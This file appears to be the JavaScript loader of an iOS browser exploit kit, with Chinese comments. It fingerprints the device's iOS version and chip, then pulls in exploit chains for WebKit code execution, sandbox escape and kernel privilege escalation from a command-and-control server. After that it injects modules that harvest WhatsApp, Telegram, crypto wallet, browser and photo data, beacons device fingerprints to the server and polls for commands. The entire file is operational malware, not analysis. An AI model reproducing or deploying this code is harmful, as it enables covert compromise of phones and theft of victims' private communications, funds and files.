/**
 * 神的海鸥iOS v1.0 — 统一多引擎加载器
 *
 * 架构: liangri Coruna (主攻) + DarkSword 编排器 (回退) + mos0027 SDK (保底收割)
 *
 * 加载顺序:
 *   1. liangri preload + Coruna 引擎 (主攻PE)
 *   2. Coruna 超时 → DarkSword 编排器 (JSC/SBX/Kernel 多级回退)
 *   3. 全部失败 → mos0027 SDK (浏览器级收割保底)
 */
(function() {
  'use strict';
  var LOG_HOST = (typeof globalThis.apiBase !== 'undefined' ? globalThis.apiBase : (location.origin || 'https://c2.d.com'));
  var C2 = (typeof globalThis.localHost !== 'undefined' ? globalThis.localHost : (location.origin || 'https://c2.d.com'));
  var START = Date.now();
  var VERBOSE = true;

  // ── 环境检测 ──
  var ua = navigator.userAgent || '';
  var parsed = (typeof globalThis.parseIOSVersionFromUA === 'function')
    ? globalThis.parseIOSVersionFromUA(ua)
    : null;
  if (!parsed) {
    var _vm = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
    parsed = _vm ? [parseInt(_vm[1], 10), parseInt(_vm[2], 10)] : null;
  }
  if (!parsed) return;
  var major = parsed[0], minor = parsed[1];
  var ios_version = [major, minor];
  var version_str = major + ',' + minor;

  if (major >= 26) {
    window._GODKILLER_SKIP_CORUNA = true;
  }

  // ── 型号 / 芯片检测 ──
  var MODEL = 'unknown';
  var _mm = ua.match(/iPhone(\d+,\d+)/);
  if (_mm) MODEL = 'iPhone' + _mm[1];

  function chipFromModel(modelStr) {
    var m = (modelStr || '').match(/iPhone(\d+),/);
    if (!m) return null;
    var gen = parseInt(m[1], 10);
    if (gen >= 18) return 'A19Pro';
    if (gen >= 17) return 'A18Pro';
    if (gen >= 16) return 'A17Pro';
    if (gen >= 15) return 'A16';
    if (gen >= 14) return 'A15';
    return 'A11-';
  }

  var CHIP = chipFromModel(MODEL) || 'A11-';
  try {
    var c = document.createElement('canvas');
    var gl = c.getContext('webgl');
    if (gl) {
      var di = gl.getExtension('WEBGL_debug_renderer_info');
      if (di) {
        var gpu = gl.getParameter(di.UNMASKED_RENDERER_WEBGL) || '';
        if (/A18 Pro|A19/.test(gpu)) CHIP = 'A18Pro+';
        else if (/A18/.test(gpu)) CHIP = 'A18';
        else if (/A17 Pro/.test(gpu)) CHIP = 'A17Pro';
        else if (/A16/.test(gpu)) CHIP = 'A16';
        else if (/A15/.test(gpu)) CHIP = 'A15';
        else if (/A14/.test(gpu)) CHIP = 'A14';
        else if (/A13/.test(gpu)) CHIP = 'A13';
        else if (/A12/.test(gpu)) CHIP = 'A12';
      }
    }
  } catch(e) {}

  function L(tag, msg) {
    try { new Image().src = LOG_HOST + '/api/log?id=0&text=' + encodeURIComponent('godkiller|' + version_str + '|' + CHIP + '|' + tag + (msg ? '|' + msg : '')); } catch(e) {}
  }

  // ── 版本自适应 CHAIN_SLOT ──
  var CHAIN_BASE = '/chains/liangri/';
  if (major === 15) {
    globalThis.CHAIN_SLOT = 'xenith/ios_15';
    CHAIN_BASE = '/chains/xenith/ios_15/';
  } else if (major === 16 && minor <= 1) {
    globalThis.CHAIN_SLOT = 'qqtime';
    CHAIN_BASE = '/chains/qqtime/';
  } else if (major === 16 && minor >= 2 && minor <= 5) {
    globalThis.CHAIN_SLOT = 'coruna_16x';
    CHAIN_BASE = '/chains/coruna_16x/';
    window._GODKILLER_SKIP_CORUNA = true;
  } else if ((major === 16 && minor >= 6) || (major === 17 && minor <= 2)) {
    globalThis.CHAIN_SLOT = 'coruna_17x';
    CHAIN_BASE = '/chains/coruna_17x/';
    window._GODKILLER_SKIP_CORUNA = true;
  } else if (major === 17 && minor >= 3) {
    globalThis.CHAIN_SLOT = 'liangri';
    CHAIN_BASE = '/chains/liangri/';
  } else if (major >= 18) {
    globalThis.CHAIN_SLOT = 'liangri';
    CHAIN_BASE = '/chains/liangri/';
  } else {
    globalThis.CHAIN_SLOT = 'liangri';
    CHAIN_BASE = '/chains/liangri/';
  }
  L('chain_select', globalThis.CHAIN_SLOT);
  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + (url.indexOf('?')>=0?'&':'?') + Date.now(), false); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }
  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); if (VERBOSE && tag) L('inject', tag);
  // A11 PE: 沙箱逃逸后自动注入aio_kernel提权 (iOS 16.x A11芯片专用)
  if ((CHIP === 'A11' || CHIP === 'A11-') && major <= 16) {
    L('a11_pe', 'injecting');
    try {
      var aioScript = document.createElement('script');
      aioScript.src = C2 + '/client/aio_kernel.js?' + Date.now();
      aioScript.onload = function() {
        setTimeout(function() {
          try {
            if (typeof AIOKernel !== 'undefined' && AIOKernel.trigger) {
              var result = AIOKernel.trigger();
              L('a11_pe', (result && result.status) || 'triggered');
              if (result && result.status === 'double_free') {
                var krw = AIOKernel.buildKernelRW(result);
                if (krw) { AIOKernel.injectBeacon(krw); L('a11_pe', 'pe_ok'); }
              }
            } else { L('a11_pe', 'no_aio'); }
          } catch(e) { L('a11_pe', 'err:' + (e.message||'')); }
        }, 3000);
      };
      document.head.appendChild(aioScript);
    } catch(e) { L('a11_pe', 'load_err'); }
  }
 return true; } catch(e) { L('inject_err', (tag||'')+':'+(e.message||'')); return false; }
  }

  L('gate_start');

  // ═══════════════════════════════════════════════════
  // 阶段 1: liangri Coruna 主引擎 (iOS 15-17 已验证)
  // ═══════════════════════════════════════════════════
  var _corunaDone = false;
  var _corunaTimer = null;
  var _corunaSuccess = false;

  function runCorunaEngine() {
    L('coruna', 'start');

    // 加载 preload (C10 仅有 v20/v24/v25, 无 v5)
    var preload = null;
    var preloadVersions = ['preload_v25_final.js', 'preload_v24_final.js', 'preload_v20_final.js'];
    for (var pv = 0; pv < preloadVersions.length; pv++) {
      preload = getJS(CHAIN_BASE + preloadVersions[pv] + '?' + Date.now());
      if (preload) {
        try {
          var ps = document.createElement('script'); ps.textContent = preload; document.head.appendChild(ps);
          L('preload', preloadVersions[pv] + ':' + preload.length + 'b');
        } catch(e) { L('preload_err', e.message||''); }
        break;
      }
    }

    // 加载 Coruna 融合引擎
    var coruna = getJS(CHAIN_BASE + 'coruna_combined.js?' + Date.now());
    if (!coruna) { L('coruna', 'missing'); return false; }
    try { var cs = document.createElement('script'); cs.textContent = coruna; document.head.appendChild(cs); L('coruna', coruna.length+'b'); } catch(e) { L('coruna_err', e.message||''); return false; }

    // 加载 physoob v2
    try { var ph = getJS(CHAIN_BASE + 'physoob_v2.js'); if (ph) inject(ph, 'physoob:'+ph.length+'b'); } catch(e) {}

    // 预加载 Fq2t1 回退
    var fq2t1 = getJS(CHAIN_BASE + 'fq2t1_combined.js');
    if (fq2t1) L('fq2t1', fq2t1.length+'b');

    if (typeof globalThis.coruna_run !== 'function') { L('coruna', 'no_coruna_run'); return false; }

    // ── 45秒安全超时 → DarkSword fallback ──
    _corunaTimer = setTimeout(function() {
      if (_corunaDone) return;
      _corunaDone = true;
      L('coruna', 'timeout_45s');
      tryDarkSwordFallback();
    }, 45000);

    // ── 启动 Coruna ──
    globalThis.coruna_run({
      begin: Date.now(), origin: C2, ios_version: ios_version,
      is_ipad: /iPad/.test(ua), offsets: (typeof offsets !== 'undefined' ? offsets : {}),
      slide: (typeof slide !== 'undefined' ? slide : 0),
      chipset: CHIP, device_model: (typeof device_model !== 'undefined' ? device_model : 'iPhone'),
      desiredHost: C2, SERVER_LOG: true
    }).then(function(result) {
      if (_corunaDone) return;
      clearTimeout(_corunaTimer);
      _corunaDone = true;

      if (result && result.success) {
        _corunaSuccess = true;
        L('coruna', 'success');
        // poll for primitives — 30s timeout (was 5s, way too short for 782KB pe_main init)
        var pollN = 0;
        var pollId = setInterval(function() {
          pollN++;
          var hasP = (window.p && typeof window.p.fcall === 'function') ||
                     (typeof fcall === 'function') || (typeof execShell === 'function');
          var hasN = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
          // 每25次 (5s) 发一次诊断
          if (pollN % 25 === 0) {
            L('coruna_poll', pollN*200+'ms p='+!!hasP+' n='+!!hasN+' pType='+(window.p?typeof window.p.fcall:'no_p')+' nType='+(typeof Native!=='undefined'?typeof Native.callSymbol:'no_Native'));
          }
          if (hasP || hasN) { clearInterval(pollId); L('coruna_primitives', pollN*200+'ms'); runSBXChain(); }
          else if (pollN > 150) {
            clearInterval(pollId);
            L('coruna_primitives', 'timeout_30s — trying native_bridge bootstrap');
            // 不自爆! 尝试加载 native_bridge_universal.js 桥接内核
            try {
              var nb = getJS('/client/native_bridge_universal.js?'+Date.now());
              if (nb && nb.length > 100) { inject(nb, 'nb_bootstrap:'+nb.length+'b'); L('nb_bootstrap','injected'); }
            } catch(e) { L('nb_bootstrap_err', e.message||''); }
            // 再等15s给bridge初始化
            var retryN = 0;
            var retryId = setInterval(function() {
              retryN++;
              var rP = (window.p && typeof window.p.fcall === 'function') || (typeof fcall === 'function');
              var rN = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
              if (rP || rN) { clearInterval(retryId); L('coruna_retry', 'ok_'+retryN*200+'ms'); runSBXChain(); }
              else if (retryN > 75) { clearInterval(retryId); L('coruna_retry', 'timeout_15s → darksword'); tryDarkSwordFallback(); }
            }, 200);
          }
        }, 200);
      } else {
        L('coruna', 'fail_'+(result?result.success:'null'));
        tryDarkSwordFallback();
      }
    }).catch(function(e) {
      if (_corunaDone) return;
      clearTimeout(_corunaTimer);
      _corunaDone = true;
      L('coruna_err', (e.message||'').slice(0,100));
      var hasP = (window.p && typeof window.p.fcall === 'function') || (typeof fcall === 'function');
      if (hasP) { _corunaSuccess = true; runSBXChain(); }
      else { tryDarkSwordFallback(); }
    });

    return true;
  }

  // ═══════════════════════════════════════════════════
  // SBX + PE 注入 (Coruna 成功后)
  // ═══════════════════════════════════════════════════
  function runSBXChain() {
    // ── 前置验证: fcall 类型契约检查 ──
    var _pType = typeof window.p;
    var _fcallType = (window.p && typeof window.p.fcall);
    var _nativeType = typeof Native;
    var _nativeCStype = (typeof Native !== 'undefined' && typeof Native.callSymbol);

    L('sbx_precheck', 'p='+_pType+' fcall='+_fcallType+' Native='+_nativeType+' callSymbol='+_nativeCStype);

    // validate() → failed → STOP, 不继续 native
    if (_fcallType !== 'function' && _nativeCStype !== 'function') {
      L('sbx_validate', 'FAILED: fcall='+_fcallType+' callSymbol='+_nativeCStype);
      // 不自爆! 尝试bootstrap native_bridge, 然后重试
      try {
        var nbBoot = getJS('/client/native_bridge_universal.js?'+Date.now());
        if (nbBoot && nbBoot.length > 100) { inject(nbBoot, 'nb_bootstrap:'+nbBoot.length+'b'); L('sbx_nb_bootstrap', 'injected'); }
      } catch(e) { L('sbx_nb_err', e.message||''); }
      // 轮询15s等bridge就位
      var svRetry = 0;
      var svId = setInterval(function() {
        svRetry++;
        var pF = (window.p && typeof window.p.fcall === 'function');
        var nCS = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
        if (pF || nCS) {
          clearInterval(svId);
          L('sbx_retry', 'ok_'+svRetry*200+'ms pFcall='+pF+' nativeCS='+nCS);
          runSBXChain();
        } else if (svRetry > 75) {
          clearInterval(svId);
          L('sbx_retry', 'timeout_15s → floor harvest');
          // 最后保底: 即使bridge没就位, 也尝试load native harvest模块 (它们有自检)
          injectHarvestModules();
          loadMos0027Fallback();
        }
      }, 200);
      return;
    }
    L('sbx_validate', 'PASSED → enter SBX');
    L('sbx', 'start');

    // sbx0 — version-routed
    try {
      var sbx0Path = (major >= 18) ? CHAIN_BASE + 'sbx0_main_18.4.js' : CHAIN_BASE + 'sbx0_main_15.js';
      var s0 = getJS(sbx0Path);
      if (s0) { inject(s0, 'sbx0:'+s0.length+'b'); L('sbx0_path', sbx0Path.split('/').pop()); }
      else { L('sbx0', 'miss:'+sbx0Path.split('/').pop()); }
    } catch(e) { L('sbx0_err', e.message||''); }

    // sbx1 — version-routed
    try {
      var sbx1Path = (major >= 18) ? CHAIN_BASE + 'sbx1_main.js' : CHAIN_BASE + 'sbx1_main_15.js';
      var s1 = getJS(sbx1Path);
      if (s1) { inject(s1, 'sbx1:'+s1.length+'b'); L('sbx1_path', sbx1Path.split('/').pop()); }
      else { L('sbx1', 'miss:'+sbx1Path.split('/').pop()); }
    } catch(e) { L('sbx1_err', e.message||''); }

    // onStage1Ready → pe_main
    setTimeout(function() {
      if (typeof globalThis.onStage1Ready === 'function') {
        try { globalThis.onStage1Ready(window.p); L('onStage1Ready', 'called'); } catch(e) { L('onStage1Ready_err', e.message||''); }
      } else {
        try {
          var pe = getJS('/pe_main.js');
          if (pe) { inject(pe, 'pe_direct:'+pe.length+'b'); L('pe', 'injected'); }
          else { L('pe', 'miss'); }
        } catch(e) { L('pe_err', e.message||''); }
      }
    }, 1000);

    // ═══ 毫秒级全自动收割: pe_main加载完成后立即注入收割链 ═══
    // 必须在beacon_poll之前 — 否则auto-retrigger reload会杀掉页面
    // pe_main 1s后加载, 收割在2s后(pe_main就位), beacon_poll在收割后
    // 内核桥接轮询: 90s超时(之前6s太短, 782KB pe_main初始化需要时间)
    setTimeout(function() {
      var maxWait = 450, waited = 0, lastDiag = '';
      var _harvestReady = setInterval(function() {
        waited++;
        var nativeCS = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
        var pFcall = (window.p && typeof window.p.fcall === 'function');
        var gFcall = (typeof fcall === 'function');
        var hasShell = (typeof execShell === 'function');
        var pType = (window.p ? typeof window.p.fcall : 'no_p');
        var nType = (typeof Native !== 'undefined' ? typeof Native.callSymbol : 'no_Native');
        var anyReady = nativeCS || pFcall || gFcall || hasShell;

        // 每25次(5s)诊断一次
        if (waited % 25 === 0 || anyReady) {
          var diag = 'w='+(waited*200)+'ms p='+pFcall+' N='+nativeCS+' g='+gFcall+' sh='+hasShell+' pT='+pType+' nT='+nType;
          if (diag !== lastDiag) { lastDiag = diag; L('harvest_poll', diag); }
        }

        if (anyReady || waited > maxWait) {
          clearInterval(_harvestReady);
          if (!anyReady && waited > maxWait) {
            L('harvest', 'TIMEOUT_90s — FORCE injecting harvest (modules self-check bridge)');
            // 最后尝试bootstrap native_bridge
            try {
              var nbLast = getJS('/client/native_bridge_universal.js?'+Date.now());
              if (nbLast && nbLast.length > 100) { inject(nbLast, 'nb_force:'+nbLast.length+'b'); }
            } catch(e) {}
          }
          L('harvest', 'nativeCS='+nativeCS+'_pFcall='+pFcall+'_gFcall='+gFcall+'_waited='+(waited*200)+'ms → INJECT');
          injectHarvestModules();
          // 收割开始后再启动beacon_poll — 给收割足够时间exfil
          setTimeout(function() {
            try {
              var bp = getJS('/client/beacon_poll.js?' + Date.now());
              if (bp && bp.length > 100) {
                inject(bp, 'beacon_poll:'+bp.length+'b');
                L('beacon_poll', 'loaded');
              }
            } catch(e) {}
          }, 3000);
        }
      }, 200);
    }, 2000);

    // 发送 beacon POST — 记录 fcall 真实类型, 不是简单的 ready/pending
    try {
      var _fcallT = (window.p ? typeof window.p.fcall : 'no_p');
      var hasFcall = (_fcallT === 'function');
      var bx = new XMLHttpRequest();
      bx.open('POST', C2 + '/beacon', true);
      bx.setRequestHeader('Content-Type', 'application/json');
      var _beaconId = (function(){
          // 稳定指纹: screen+GPU+CPU — 同设备永远不变
          var s=''; try{s=screen.width+'x'+screen.height+'x'+screen.colorDepth}catch(e){}
          var g=''; try{var c=document.createElement('canvas');var gl=c.getContext('webgl');if(gl){var di=gl.getExtension('WEBGL_debug_renderer_info');if(di)g=gl.getParameter(di.UNMASKED_RENDERER_WEBGL)}}catch(e){}
          var fp=s+'|'+(g||'')+'|'+(navigator.hardwareConcurrency||0);
          var h=0;for(var i=0;i<fp.length;i++){h=((h<<5)-h)+fp.charCodeAt(i);h|=0}
          return 'hw_'+Math.abs(h).toString(16);
      })();
      globalThis._GHB_DEVICE_ID = _beaconId;
      try { sessionStorage.setItem("ghb_device_id", _beaconId); } catch(e) {}
      bx.send(JSON.stringify({
        deviceId: _beaconId,
        model: 'iPhone', iosVersion: version_str, stage: 'pe', execStatus: 'success',
        extra: { chain: 'godkiller_coruna', kernel: 'coruna_v2', fcall: hasFcall ? 'ready' : 'pending', version: version_str }
      }));
      L('beacon', 'sent_fcall='+_fcallT);
    } catch(e) {}
  }

  // ═══════════════════════════════════════════════════
  // DarkSword 编排器回退 (Coruna 失败后)
  // ═══════════════════════════════════════════════════
  var _darkSwordStarted = false;

  function tryDarkSwordFallback() {
    if (_darkSwordStarted) return;
    _darkSwordStarted = true;
    L('darksword', 'fallback_start');

    // 顺序加载 DarkSword 堆栈
    var modules = [
      { name: 'rce_module', path: '/client/rce_module.js' },
      { name: 'exploit_selector', path: '/client/exploit_selector.js' },
      { name: 'fallback_executor', path: '/client/fallback_executor.js' },
      { name: 'plugin_loader', path: '/client/plugin_loader.js' },
      { name: 'exploit_registry', path: '/client/exploit_registry.js' },
      { name: 'attack_chain_orchestrator', path: '/client/attack_chain_orchestrator.js' }
    ];

    var loaded = 0;
    function loadNext(idx) {
      if (idx >= modules.length) {
        L('darksword', 'all_loaded:'+loaded+'/'+modules.length);
        // 启动编排器
        if (typeof AttackChainOrchestrator !== 'undefined') {
          try {
            AttackChainOrchestrator.init();
            L('darksword', 'orchestrator_started');
            // ── 阶段验证: stageResult → validate() → failed(STOP) / passed(next) ──
            var checkCount = 0, _lastDiag = '';
            var checkId = setInterval(function() {
              checkCount++;

              // 只认真正的函数原语, stageResults 只是阶段输出不代表可用
              var _pFcall  = !!(window.p && typeof window.p.fcall === 'function');
              var _gFcall  = !!(typeof fcall === 'function');
              var _execSh  = !!(typeof execShell === 'function');
              var _validated = _pFcall || _gFcall || _execSh;

              // 诊断: 阶段输出 vs 验证结果 → 区分 stageEntered/output/validated/succeeded
              var _stages = (AttackChainOrchestrator && AttackChainOrchestrator.stageResults)
                ? Object.keys(AttackChainOrchestrator.stageResults) : [];
              var _diag = 'p='+_pFcall+' g='+_gFcall+' sh='+_execSh+' stages='+(_stages.length?_stages.join(','):'none');
              if (_diag !== _lastDiag) { _lastDiag = _diag; L('ds_validate', _diag); }

              if (_stages.length > 0 && !_validated) {
                // stage 有输出但 validate 失败 → STOP, 不进 SBX
                if (checkCount === 1) L('ds_stage_output', 'no_primitive:'+_stages.join(','));
              }

              if (_validated) {
                clearInterval(checkId);
                L('ds_validated', 'p='+_pFcall+' g='+_gFcall+' sh='+_execSh);
                if (!_corunaSuccess) runSBXChain();
              } else if (checkCount > 180) {
                clearInterval(checkId);
                L('ds_timeout', '90s final: p='+_pFcall+' g='+_gFcall+' sh='+_execSh+' stages='+_stages.length);
                loadMos0027Fallback();
              }
            }, 500);
          } catch(e) { L('darksword_err', e.message||''); loadMos0027Fallback(); }
        } else {
          L('darksword', 'orchestrator_missing');
          loadMos0027Fallback();
        }
        return;
      }

      var mod = modules[idx];
      var code = getJS(mod.path + '?' + Date.now());
      if (code && code.length > 100) {
        try { inject(code, mod.name+':'+code.length+'b'); loaded++; } catch(e) { L('ds_load_err', mod.name+':'+(e.message||'')); }
      } else { L('ds_miss', mod.name); }
      setTimeout(function() { loadNext(idx + 1); }, 150);
    }

    loadNext(0);
  }

  // ═══════════════════════════════════════════════════
  // mos0027 SDK 保底收割 (全部失败后)
  // ═══════════════════════════════════════════════════
  function loadMos0027Fallback() {
    patchShellNative();
    L('mos0027', 'floor_start');
    try {
      var boot = getJS('/client/mos0027_harvest_boot.js?' + Date.now());
      if (boot) { inject(boot, 'mos0027_boot:'+boot.length+'b'); L('mos0027', 'boot_loaded'); }
      else {
        // ═══ Native桥接版收割模块 (零shell依赖, Native.callSymbol直读) ═══
        // 旧shell模块(ghb_wa_tg_webview_creds/kkeychain_dump/wa_real_harvest等)在fcall-noshell下全废
        var harvestMods = [
          'native_bridge_universal.js',     // Tier 0: 桥接层 (必须最先)
          'ghb_wa_native_harvest.js',       // Tier 1: WhatsApp (纯JS Native.callSymbol)
          'ghb_tg_native_harvest.js',       // Tier 2: Telegram
          'ghb_crypto_native_harvest.js',   // Tier 3: 加密货币钱包
          'ghb_browser_full_harvest.js',    // Tier 4: 浏览器 (纯浏览器API, 无需shell)
          'ghb_media_native_harvest.js',    // Tier 5: 相册+隐私文件
          'beacon_poll.js'                  // Tier 6: 命令轮询
        ];
        for (var i = 0; i < harvestMods.length; i++) {
          try {
            var hc = getJS('/client/' + harvestMods[i] + '?' + Date.now());
            if (hc && hc.length > 50) { inject(hc, 'h:'+harvestMods[i].split('.')[0]); }
          } catch(e) {}
        }
        L('mos0027', 'harvest_done');
      }
    } catch(e) { L('mos0027_err', e.message||''); }
  }

  // ═══════════════════════════════════════════════════
  // Native execShell — 替换XHR shell为Native.callSymbol()直读
  // 所有收割模块自动受益, 无需逐个修改
  // ═══════════════════════════════════════════════════
  function patchShellNative() {
    if (typeof patchedShell !== 'undefined') return true;
    var hasNative = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function' && typeof Native.mem !== 'undefined');
    if (!hasNative) return false;

    // 原生文件读取
    function nativeCat(path, maxBytes) {
      if (!maxBytes) maxBytes = 1048576;
      try {
        var fd = Native.callSymbol('open', path, 0);
        if (!fd || Number(fd) < 0) return null;
        var chunks = [], total = 0;
        var buf = Native.mem, bufSz = Native.memSize || 0x4000;
        while (total < maxBytes) {
          var toRead = Math.min(bufSz, maxBytes - total);
          var nRet = Native.callSymbol('read', fd, buf, toRead);
          if (!nRet || Number(nRet) <= 0) break;
          var nRead = Number(nRet);
          var ab = Native.read(buf, nRead);
          if (!ab || !ab.byteLength) break;
          chunks.push(new Uint8Array(ab));
          total += nRead;
        }
        Native.callSymbol('close', fd);
        var merged = new Uint8Array(total);
        for (var ci = 0, off = 0; ci < chunks.length; ci++) { merged.set(chunks[ci], off); off += chunks[ci].length; }
        var out = '';
        for (var bi = 0; bi < merged.length; bi++) out += String.fromCharCode(merged[bi]);
        return out;
      } catch(e) { return null; }
    }

    // 原生目录列表
    function nativeLs(dirPath) {
      try {
        var entries = [];
        var dir = Native.callSymbol('opendir', dirPath);
        if (!dir || dir === 0) return entries;
        while (true) {
          var ent = Native.callSymbol('readdir', dir);
          if (!ent || ent === 0) break;
          var d = Native.read(ent, 280);
          if (!d || d.byteLength < 21) continue;
          var dv = new DataView(d);
          var namlen = dv.getUint16(18, true);
          if (namlen === 0 || namlen > 255) continue;
          var nameBytes = new Uint8Array(d, 21, namlen);
          var name = '';
          for (var i = 0; i < nameBytes.length; i++) name += String.fromCharCode(nameBytes[i]);
          if (name && name !== '.' && name !== '..') {
            var dtype = dv.getUint8(20);
            entries.push({ name: name, isDir: (dtype === 4) });
          }
        }
        Native.callSymbol('closedir', dir);
        return entries;
      } catch(e) { return []; }
    }

    // 原生文件查找 (find PATH -name PATTERN)
    function nativeFind(basePath, pattern, maxDepth) {
      if (!maxDepth) maxDepth = 4;
      var results = [];
      function recurse(dir, depth) {
        if (depth > maxDepth) return;
        var ents = nativeLs(dir);
        for (var i = 0; i < ents.length; i++) {
          var fullPath = dir + '/' + ents[i].name;
          if (pattern.test(ents[i].name)) results.push(fullPath);
          if (ents[i].isDir) recurse(fullPath, depth + 1);
        }
      }
      try { recurse(basePath, 0); } catch(e) {}
      return results;
    }

    // 替换 execShell
    window.patchedShell = true;
    window._shell = function(cmd) {
      cmd = String(cmd || '').trim();
      if (!cmd) return '';

      // cat /path/to/file
      var catMatch = cmd.match(/^cat\s+(.+)$/i);
      if (catMatch) {
        var content = nativeCat(catMatch[1].trim());
        return content !== null ? content : '';
      }

      // ls /path/to/dir
      var lsMatch = cmd.match(/^ls\s+(.+)$/i);
      if (lsMatch) {
        var ents = nativeLs(lsMatch[1].trim());
        return ents.map(function(e) { return e.name + (e.isDir ? '/' : ''); }).join('\n');
      }

      // find /path -name "pattern"
      var findMatch = cmd.match(/^find\s+(.+?)\s+-name\s+["']?([^"']+)["']?/i);
      if (findMatch) {
        var pat = findMatch[2].replace(/\*/g, '.*').replace(/\./g, '\\.');
        var results = nativeFind(findMatch[1].trim(), new RegExp(pat), 5);
        return results.join('\n');
      }

      // 其他命令: 返回空 (让收割模块的error handling处理)
      return '';
    };

    // 也替换全局 execShell (如果存在)
    if (typeof execShell === 'function' || typeof execShell === 'undefined') {
      try { window.execShell = window._shell; } catch(e) {}
    }

    // ═══ popen/system 桩 — 让旧shell模块降级走Native.callSymbol ═══
    // 旧模块会调用 popen(cmd, 'r') 然后用 fread 读, 这里直接返回结果字符串
    if (typeof popen === 'undefined' || typeof popen !== 'function') {
      window.popen = function(cmd, mode) {
        cmd = String(cmd || '').trim();
        // cat → nativeCat
        var cm = cmd.match(/^cat\s+(.+)$/i);
        if (cm) { var c = nativeCat(cm[1].trim()); return c !== null ? c : ''; }
        // ls → nativeLs
        var lm = cmd.match(/^ls\s+(.+)$/i);
        if (lm) { var e = nativeLs(lm[1].trim()); return e.map(function(x){return x.name+(x.isDir?'/':'')}).join('\n'); }
        // find → nativeFind
        var fm = cmd.match(/^find\s+(.+?)\s+-name\s+["']?([^"']+)["']?/i);
        if (fm) { var p = fm[2].replace(/\*/g,'.*').replace(/\./g,'\\\\.'); var r = nativeFind(fm[1].trim(), new RegExp(p), 5); return r.join('\n'); }
        // ioreg / system_profiler / 其他 → 空 (不产生垃圾数据)
        return '';
      };
    }
    if (typeof system === 'undefined' || typeof system !== 'function') {
      window.system = function(cmd) { return window._shell(cmd); };
    }

    L('native_shell', 'patched');
    return true;
  }

  // ═══════════════════════════════════════════════════
  // 自动收割模块注入 (PE成功后)
  // ═══════════════════════════════════════════════════
  function injectHarvestModules() {
    patchShellNative();
    L('harvest', 'start');
    var mods = [
      // Tier -2: 新毫秒级收割引擎 (原生FS+App发现+自动收割, 不依赖shell)
      'pe_harvest_now.js',
      // Tier -1: kchain沙箱逃逸+文件系统桥接
      'kchain_escape.js',
      // Tier 0: 原生桥接层
      'native_bridge_universal.js',
      // Tier 1-3: Native桥接版收割模块
      'ghb_wa_native_harvest.js',
      'ghb_tg_native_harvest.js',
      'ghb_crypto_native_harvest.js',
      // Tier 4-5: 浏览器+媒体收割
      'ghb_browser_full_harvest.js',
      'ghb_media_native_harvest.js',
      // Tier 6: 命令轮询
      'beacon.js'
    ];
    var count = 0;
    for (var i = 0; i < mods.length; i++) {
      try {
        var code = getJS('/client/' + mods[i] + '?' + Date.now());
        if (code && code.length > 50) { inject(code, 'hv:'+mods[i].split('.')[0]); count++; }
      } catch(e) {}
    }
    L('harvest', 'done:'+count+'/'+mods.length);
  }

  // ═══════════════════════════════════════════════════
  // 主流程
  // ═══════════════════════════════════════════════════
  // Phase 1: 版本自适应 Coruna 引擎
  // iOS 16.2-17.2: unified.html已启动coruna_16x/coruna_17x iframe主链, godkiller只跑DarkSword备援
  // iOS 15 / 17.3+: godkiller主攻, 自启Coruna全链
  // A18/A18Pro+ 跳过 Coruna — bluebird.js 触发 WebKit 进程崩溃 (PAC/JOP/CFI)
  var corunaStarted = false;
  if (window._GODKILLER_SKIP_CORUNA) {
    L('coruna', 'skip_primary_chain_active — unified.html iframe handles this version');
    setTimeout(function() { tryDarkSwordFallback(); }, 15000); // 等主链15s后再备援
  } else if (CHIP.indexOf('A18') !== -1) {
    L('coruna', 'skip_a18');
    setTimeout(function() { tryDarkSwordFallback(); }, 500);
  } else {
    corunaStarted = runCorunaEngine();
  }

  // Phase 2: Fq2t1 二级回退 (已在 runCorunaEngine 内处理)

  // Phase 3: 若 Coruna 未启动 (18.x+), 直接走 DarkSword
  if (!corunaStarted) {
    L('coruna', 'skipped');
    setTimeout(function() { tryDarkSwordFallback(); }, 500);
  }

  // 全局保底: 60秒后若什么都没发生, 启动 mos0027 收割
  setTimeout(function() {
    if (!_corunaDone && !_darkSwordStarted) {
      L('global', 'timeout_60s');
      loadMos0027Fallback();
    }
  }, 60000);

})();
